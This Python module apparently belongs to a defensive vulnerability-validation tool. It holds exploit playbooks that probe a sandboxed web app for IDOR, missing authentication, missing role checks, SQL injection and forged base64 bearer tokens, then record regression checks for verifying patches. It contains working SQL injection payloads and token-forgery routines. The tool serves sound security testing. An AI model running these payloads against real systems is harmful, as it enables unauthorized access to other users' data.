"""Deterministic exploit playbooks for runtime validation (Feature 7).

Each playbook drives the sandboxed app only through the audited `send_http_request` tool and
returns an outcome plus a *regression check* — a machine-replayable request with a
"vulnerable_if" condition (same format as the benchmark ground truth). The Test/Verification
Agent replays that check after a patch (Feature 9): exploit blocked => fix verified.

    outcome: "confirmed" | "not_reproduced" | "not_validatable"
"""

from __future__ import annotations

import base64
import json
import re
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import quote

from tools.executor import execute_tool

INJECTION_PAYLOADS = ["' OR 1=1 OR '", "' OR '1'='1", "1 OR 1=1"]
NO_MATCH = "zz_vibeshield_nomatch_zz"


@dataclass
class Outcome:
    outcome: str
    reason: str
    exploit: dict | None = None
    regression_check: dict | None = None
    observed: dict = field(default_factory=dict)

    def as_dict(self) -> dict:
        return {
            "outcome": self.outcome,
            "reason": self.reason,
            "exploit": self.exploit,
            "regression_check": self.regression_check,
            "observed": self.observed,
        }


class Driver:
    """Thin wrapper so playbooks call the sandbox only through the Tool Executor."""

    def __init__(self, task, caller: str = "validation"):
        self.task = task
        self.caller = caller

    def request(
        self,
        method: str,
        path: str,
        *,
        as_user: str | None = None,
        headers: dict | None = None,
        json_body: Any = None,
    ) -> dict | None:
        arguments: dict[str, Any] = {"method": method, "path": path}
        if as_user:
            arguments["as_user"] = as_user
        if headers:
            arguments["headers"] = headers
        if json_body is not None:
            arguments["json"] = json_body
        result = execute_tool(
            "send_http_request", arguments, caller=self.caller, agent_task=self.task
        )
        return result.output["response"] if result.ok else None


def parse_json(body: str) -> Any:
    try:
        return json.loads(body)
    except (json.JSONDecodeError, TypeError):
        return None


def as_items(payload: Any) -> list[dict]:
    if isinstance(payload, list):
        return [x for x in payload if isinstance(x, dict)]
    if isinstance(payload, dict):
        for value in payload.values():
            if isinstance(value, list) and value and isinstance(value[0], dict):
                return [x for x in value if isinstance(x, dict)]
    return []


def markers(item: dict) -> list[str]:
    """Distinctive string values of a record (used to recognise another user's data)."""
    values = [v for v in item.values() if isinstance(v, str) and len(v) >= 4]
    return sorted(values, key=len, reverse=True)


def is_success(response: dict | None) -> bool:
    return response is not None and 200 <= response["status"] < 300


def collection_path(path: str) -> str:
    """'/api/orders/:id' -> '/api/orders';  '/api/notes/search' -> '/api/notes'.

    A trailing slash is kept ('/api/orders/:pk/' -> '/api/orders/'): Django redirects
    slash-less URLs (APPEND_SLASH) and the sandbox client does not follow redirects."""
    parts = [p for p in path.split("/") if p]
    while parts and (parts[-1].startswith(":") or parts[-1] in {"search", "find", "query"}):
        parts.pop()
    trailing = "/" if path.endswith("/") and parts else ""
    return "/" + "/".join(parts) + trailing


def check(
    login_as, method, path, *, status, body_contains=None, headers=None, min_items=None
) -> dict:
    condition: dict[str, Any] = {"status": status}
    if body_contains:
        condition["body_contains"] = body_contains
    if min_items is not None:
        condition["min_items"] = min_items
    result = {"login_as": login_as, "method": method, "path": path, "vulnerable_if": condition}
    if headers:
        result["headers"] = headers
    return result


# --- broken access control --------------------------------------------------------------------


# A generic record with distinctive values; apps ignore the fields they do not know.
SAMPLE_RECORD = {
    "title": "VibeShield private record",
    "name": "VibeShield private record",
    "content": "vibeshield-private-content-7f3a",
    "body": "vibeshield-private-content-7f3a",
    "text": "vibeshield-private-content-7f3a",
    "description": "vibeshield-private-content-7f3a",
    "note": "vibeshield-private-content-7f3a",
    "item": "VibeShield private record",
    "address": "7 VibeShield Street",
    "amount": 42,
    "total": 42,
}


def object_level(driver: Driver, route: str, method: str, users: list[dict]) -> Outcome:
    """IDOR: user A requests user B's object by id."""
    if len(users) < 2:
        return Outcome("not_validatable", "two test users are needed for an IDOR check")
    user_a, user_b = users[0]["username"], users[1]["username"]
    collection = collection_path(route)
    own_a = as_items(
        parse_json((driver.request("GET", collection, as_user=user_a) or {}).get("body"))
    )
    listing_b = driver.request("GET", collection, as_user=user_b)
    items_b = as_items(parse_json((listing_b or {}).get("body")))
    if not items_b:
        # Fresh test accounts own nothing yet (D-046): create a record as the victim through
        # the app's own create route, then look again.
        created = driver.request("POST", collection, as_user=user_b, json_body=SAMPLE_RECORD)
        if is_success(created):
            body = parse_json(created.get("body"))
            items_b = as_items(
                parse_json((driver.request("GET", collection, as_user=user_b) or {}).get("body"))
            )
            if not items_b and isinstance(body, dict) and ("id" in body or "_id" in body):
                items_b = [{**body, "id": body.get("id", body.get("_id"))}]
    if not items_b:
        return Outcome(
            "not_validatable", f"could not list {user_b}'s objects at {collection} to pick a target"
        )
    a_values = {v for item in own_a for v in markers(item)}
    param = re.findall(r":(\w+)", route)[-1]
    for item in items_b:
        object_id = item.get("id", item.get(param))
        if object_id is None:
            continue
        target = re.sub(rf":{param}\b", str(object_id), route)
        response = driver.request(method, target, as_user=user_a)
        unique = [m for m in markers(item) if m not in a_values]
        observed = {
            "as": user_a,
            "target_owner": user_b,
            "path": target,
            "status": response["status"] if response else None,
        }
        if is_success(response) and unique and any(m in response["body"] for m in unique):
            marker = next(m for m in unique if m in response["body"])
            return Outcome(
                "confirmed",
                f"{user_a} read {user_b}'s object {object_id} via {method} {target} "
                f"({response['status']})",
                exploit={"method": method, "path": target, "as_user": user_a, "victim": user_b},
                regression_check=check(user_a, method, target, status=[200], body_contains=marker),
                observed=observed,
            )
        if response is not None and response["status"] in {401, 403, 404}:
            return Outcome(
                "not_reproduced",
                f"{method} {target} as {user_a} returned {response['status']}",
                observed=observed,
            )
    return Outcome("not_reproduced", "no other user's object was returned")


def unauthenticated(driver: Driver, route: str) -> Outcome:
    """Missing authentication (CWE-306, D-047): read a record with no login at all."""
    target = route
    if ":" in route:
        listing = driver.request("GET", collection_path(route))
        items = as_items(parse_json((listing or {}).get("body")))
        param = re.findall(r":(\w+)", route)[-1]
        object_id = next(
            (
                i.get("id", i.get("_id", i.get(param)))
                for i in items
                if i.get("id", i.get("_id", i.get(param))) is not None
            ),
            None,
        )
        if object_id is None:
            created = driver.request("POST", collection_path(route), json_body=SAMPLE_RECORD)
            body = parse_json((created or {}).get("body")) if is_success(created) else None
            if isinstance(body, dict):
                object_id = body.get("id", body.get("_id"))
        if object_id is None:
            return Outcome("not_validatable", f"no record found at {collection_path(route)}")
        target = re.sub(rf":{param}\b", str(object_id), route)
    response = driver.request("GET", target)
    observed = {
        "as": "anonymous",
        "path": target,
        "status": response["status"] if response else None,
    }
    if is_success(response) and (response.get("body") or "").strip() not in ("", "{}", "[]"):
        return Outcome(
            "confirmed",
            f"GET {target} returned data with no login ({response['status']})",
            exploit={"method": "GET", "path": target, "as_user": None},
            regression_check=check(None, "GET", target, status=[200]),
            observed=observed,
        )
    if response is not None and response["status"] in {401, 403}:
        return Outcome(
            "not_reproduced",
            f"GET {target} requires a login ({response['status']})",
            observed=observed,
        )
    return Outcome("not_validatable", f"GET {target} returned no data", observed=observed)


def function_level(driver: Driver, route: str, method: str, users: list[dict]) -> Outcome:
    """Missing role check: a non-admin user calls an admin-only route."""
    regular = next((u for u in users if u.get("role", "user") != "admin"), None)
    if regular is None:
        return Outcome("not_validatable", "a non-admin test user is needed")
    response = driver.request(method, route, as_user=regular["username"])
    observed = {
        "as": regular["username"],
        "path": route,
        "status": response["status"] if response else None,
    }
    if is_success(response):
        return Outcome(
            "confirmed",
            f"non-admin {regular['username']} called {method} {route} ({response['status']})",
            exploit={"method": method, "path": route, "as_user": regular["username"]},
            regression_check=check(regular["username"], method, route, status=[200, 201, 204]),
            observed=observed,
        )
    return Outcome(
        "not_reproduced",
        f"{method} {route} returned {observed['status']} for a non-admin",
        observed=observed,
    )


# --- injection --------------------------------------------------------------------------------


def query_params(snippet: str) -> list[str]:
    names = re.findall(r"req\.query\.(\w+)", snippet or "")
    names += re.findall(r"req\.query\[['\"](\w+)['\"]\]", snippet or "")
    return list(dict.fromkeys(names)) or ["q"]


def sql_injection(
    driver: Driver, route: str, method: str, users: list[dict], snippet: str
) -> Outcome:
    if not users:
        return Outcome("not_validatable", "a test user is needed")
    user_a = users[0]["username"]
    user_b = users[1]["username"] if len(users) > 1 else None
    b_markers: list[str] = []
    if user_b:
        own_b = as_items(
            parse_json(
                (driver.request("GET", collection_path(route), as_user=user_b) or {}).get("body")
            )
        )
        own_a = as_items(
            parse_json(
                (driver.request("GET", collection_path(route), as_user=user_a) or {}).get("body")
            )
        )
        a_values = {v for item in own_a for v in markers(item)}
        b_markers = [m for item in own_b for m in markers(item) if m not in a_values]
    for param in query_params(snippet):
        baseline = driver.request("GET", f"{route}?{param}={NO_MATCH}", as_user=user_a)
        base_rows = len(as_items(parse_json((baseline or {}).get("body"))))
        for payload in INJECTION_PAYLOADS:
            path = f"{route}?{param}={quote(payload, safe='')}"
            response = driver.request("GET", path, as_user=user_a)
            if not is_success(response):
                continue
            rows = as_items(parse_json(response["body"]))
            leaked = next((m for m in b_markers if m in response["body"]), None)
            if leaked or len(rows) > base_rows:
                regression = (
                    check(user_a, "GET", path, status=[200], body_contains=leaked)
                    if leaked
                    else check(user_a, "GET", path, status=[200], min_items=base_rows + 1)
                )
                return Outcome(
                    "confirmed",
                    f"payload {payload!r} in `{param}` returned {len(rows)} rows "
                    f"(baseline {base_rows})" + (f", including {user_b}'s data" if leaked else ""),
                    exploit={
                        "method": "GET",
                        "path": path,
                        "as_user": user_a,
                        "parameter": param,
                        "payload": payload,
                    },
                    regression_check=regression,
                    observed={
                        "baseline_rows": base_rows,
                        "payload_rows": len(rows),
                        "status": response["status"],
                    },
                )
    return Outcome("not_reproduced", "no payload changed the query result")


# --- authentication weaknesses ----------------------------------------------------------------


def _forged_tokens(users: list[dict]) -> list[str]:
    tokens = []
    for index in range(1, max(len(users), 2) + 2):
        for template in (f"user:{index}", f"{index}", f"uid:{index}"):
            tokens.append(base64.b64encode(template.encode()).decode())
    for user in users:
        tokens.append(base64.b64encode(user["username"].encode()).decode())
    return tokens


def auth_bypass(driver: Driver, route: str, method: str, users: list[dict]) -> Outcome:
    """Missing or forgeable authentication on a protected route."""
    anonymous = driver.request(method, route)
    if is_success(anonymous):
        return Outcome(
            "confirmed",
            f"{method} {route} answers {anonymous['status']} without credentials",
            exploit={"method": method, "path": route, "as_user": None},
            regression_check=check(None, method, route, status=[200]),
            observed={"status": anonymous["status"]},
        )
    if len(users) < 1:
        return Outcome("not_validatable", "a test user is needed to compare responses")
    victim = users[-1]["username"]
    genuine = driver.request(method, route, as_user=victim)
    genuine_items = as_items(parse_json((genuine or {}).get("body")))
    victim_markers = [m for item in genuine_items for m in markers(item)]
    for token in _forged_tokens(users):
        response = driver.request(method, route, headers={"authorization": f"Bearer {token}"})
        if not is_success(response):
            continue
        leaked = next((m for m in victim_markers if m in response["body"]), None)
        if leaked or response["body"] == (genuine or {}).get("body"):
            return Outcome(
                "confirmed",
                f"forged token {token!r} was accepted on {method} {route} "
                f"and returned {victim}'s data",
                exploit={
                    "method": method,
                    "path": route,
                    "as_user": None,
                    "headers": {"authorization": f"Bearer {token}"},
                },
                regression_check=check(
                    None,
                    method,
                    route,
                    status=[200],
                    body_contains=leaked,
                    headers={"authorization": f"Bearer {token}"},
                ),
                observed={"status": response["status"], "victim": victim},
            )
    return Outcome("not_reproduced", "missing and forged credentials were rejected")


# --- replay (used by validation to verify LLM claims, and by Feature 9 after a patch) --------


def replay(driver: Driver, regression_check: dict) -> dict:
    response = driver.request(
        regression_check.get("method", "GET"),
        regression_check["path"],
        as_user=regression_check.get("login_as"),
        headers=regression_check.get("headers"),
        json_body=regression_check.get("json"),
    )
    condition = regression_check["vulnerable_if"]
    vulnerable = response is not None and response["status"] in condition["status"]
    if vulnerable and condition.get("body_contains"):
        vulnerable = condition["body_contains"] in response["body"]
    if vulnerable and condition.get("min_items") is not None:
        vulnerable = len(as_items(parse_json(response["body"]))) >= condition["min_items"]
    return {
        "vulnerable": vulnerable,
        "status": response["status"] if response else None,
        "body_excerpt": (response or {}).get("body", "")[:500],
    }
